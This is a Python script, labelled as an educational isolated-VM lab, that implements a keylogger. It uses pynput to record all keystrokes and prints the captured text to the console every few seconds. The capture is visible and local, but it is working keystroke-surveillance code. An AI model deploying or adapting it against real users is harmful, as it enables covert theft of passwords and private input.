"""
⚠️  FOR EDUCATIONAL USE ONLY — ISOLATED VM LAB
Keyboard input capture demonstration for academic purposes.
Use only in an isolated Virtual Machine environment you own.
Deploying this against real users is illegal.
"""

import pynput.keyboard
import threading


class KeyboardListener:
    """Educational keyboard input logger for isolated VM lab."""

    def __init__(self, interval=5):
        self.log = ""
        self.interval = interval
        self._stop_event = threading.Event()
        print("[*] Keyboard listener initialized")

    def process_keys(self, key):
        try:
            current_key = str(key.char)
        except AttributeError:
            if key == pynput.keyboard.Key.space:
                current_key = " "
            elif key == pynput.keyboard.Key.enter:
                current_key = "\n"
            elif key == pynput.keyboard.Key.tab:
                current_key = "\t"
            else:
                current_key = f" [{key}] "
        self.add_to_log(current_key)

    def add_to_log(self, string):
        self.log += string

    def report(self):
        """Print accumulated log every N seconds."""
        if self.log:
            print(f"[log] {self.log}")
            self.log = ""

        if not self._stop_event.is_set():
            timer = threading.Timer(self.interval, self.report)
            timer.daemon = True
            timer.start()

    def start(self):
        print(f"[*] Listening... (reporting every {self.interval}s)")
        print("[*] Press Ctrl+C to stop.\n")

        keyboard_listener = pynput.keyboard.Listener(on_press=self.process_keys)

        with keyboard_listener:
            self.report()
            try:
                keyboard_listener.join()
            except KeyboardInterrupt:
                self._stop_event.set()
                keyboard_listener.stop()
                print("\n[!] Stopping...")
                if self.log:
                    print(f"[final log] {self.log}")
                print("[+] Exited cleanly.")


if __name__ == "__main__":
    listener = KeyboardListener(interval=5)
    listener.start()